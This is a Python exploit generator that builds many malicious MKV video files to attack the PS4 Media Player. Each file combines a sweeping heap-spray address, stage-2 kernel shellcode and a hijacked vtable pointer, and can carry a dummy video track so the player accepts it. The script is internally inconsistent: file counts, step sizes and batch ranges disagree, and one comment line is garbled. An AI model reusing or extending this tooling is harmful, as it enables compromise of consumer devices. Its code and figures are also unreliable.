#!/usr/bin/env python3
"""
subdivGen.py — Spray subdivision generator.

Generates 16 MKVs that sweep SPRAY_START in 1MB steps.
ASLR base is FIXED (we're testing the spray axis, not the code axis).

Each MKV gets a 1-second dummy H.264 video track muxed in so the
PS4 Media Player lists it as playable (required for DLNA/USB).

To generate the next batch of 16, change ONE variable: SPRAY_START.

Batch 0: SPRAY_START = 0x100000000  → covers 0x100000000 - 0x1000FF0000
Batch 1: SPRAY_START = 0x101000000  → covers 0x101000000 - 0x101FF0000
Batch 2: SPRAY_START = 0x102000000  → covers 0x102000000 - 0x102FF0000
...

Usage:
  python subdivGen.py
  (outputs to subdiv_mkv/ directory)
"""

import os
import struct
import subprocess
import exploit_gen2
from exploit_gen2 import build_mkv, CALL_RBX_OFF

# ============================================================
# THE ONE VARIABLE — change this for each new batch of 16
# ============================================================
SPRAY_START = 0xFFFB8000

# ============================================================
# FIXED VALUES (do not change unless you have a reason)
# ============================================================
BASE_ADDR   = 0x802bc000
# fixed ASLR base (pick any one)SPRAY_START = 0x100700000
STEP        = 0x1000        # 1MB between spray candidates
COUNT       = 96               # files per batch
OUT_DIR     = "subdiv_mkv"
TARGET_IP   = "192.168.1.7"
TARGET_PORT = 9091

# ============================================================
# VIDEO TRACK (dummy H.264 for PS4 Media Player visibility)
# ============================================================
ADD_VIDEO   = False          # set False to generate raw (no video track)
VIDEO_W     = 1920
VIDEO_H     = 1080
VIDEO_DUR   = 5                # seconds


def mux_video_track(input_path, output_path):
    cmd = [
        "ffmpeg",
        "-f", "lavfi",
        "-i", f"color=black:s={VIDEO_W}x{VIDEO_H}:d={VIDEO_DUR}",
        "-i", input_path,
        "-c:v", "libx264", "-profile:v", "high", "-level", "4.1",
        "-c:a", "copy",
        "-map", "0:v", "-map", "1:a",
        "-y", output_path,
    ]
    subprocess.run(cmd, capture_output=True)


def main():
    os.makedirs(OUT_DIR, exist_ok=True)

    try:
        from kern_exploit_sc import get_stage2_shellcode
        sc = get_stage2_shellcode()
    except ImportError:
        sc = exploit_gen2.build_stage2_shellcode_simple()

    vtable14 = BASE_ADDR + CALL_RBX_OFF

    print(f"[*] subdivGen")
    print(f"[*] ASLR base   = 0x{BASE_ADDR:016x} (fixed)")
    print(f"[*] Spray range = 0x{SPRAY_START:016x} - 0x{SPRAY_START + (COUNT-1)*STEP:016x}")
    print(f"[*] Step        = 0x{STEP:x}")
    print(f"[*] Count       = {COUNT}")
    print(f"[*] Video track = {'ON' if ADD_VIDEO else 'OFF'}")
    print(f"[*] Output      = {OUT_DIR}/")
    print()

    for i in range(COUNT):
        spray = SPRAY_START + i * STEP

        # Monkey-patch the module-level SPRAY_START before building
        exploit_gen2.SPRAY_START = spray

        mkv = build_mkv(sc, vtable14)

        if ADD_VIDEO:
            raw_path = os.path.join(OUT_DIR, f"_tmp_{i:03d}.mkv")
            final_path = os.path.join(OUT_DIR, f"x{SPRAY_START:07x}_{i:03d}.mkv")
            with open(raw_path, "wb") as f:
                f.write(mkv)
            mux_video_track(raw_path, final_path)
            os.remove(raw_path)
            tag = "H.264+Vorbis"
        else:
            final_path = os.path.join(OUT_DIR, f"x{BASE_ADDR:07x}_{i:03d}.mkv")
            with open(final_path, "wb") as f:
                f.write(mkv)
            tag = "Vorbis only"

        print(f"  [{i:2d}] {os.path.basename(final_path):20s}  spray=0x{spray:016x}  [{tag}]")

    print()
    print(f"[+] Done. {COUNT} files in {OUT_DIR}/")
    print(f"[+] Next batch: change SPRAY_START to 0x{SPRAY_START + COUNT*STEP:016x}")
    print()

if __name__ == "__main__":
    main()
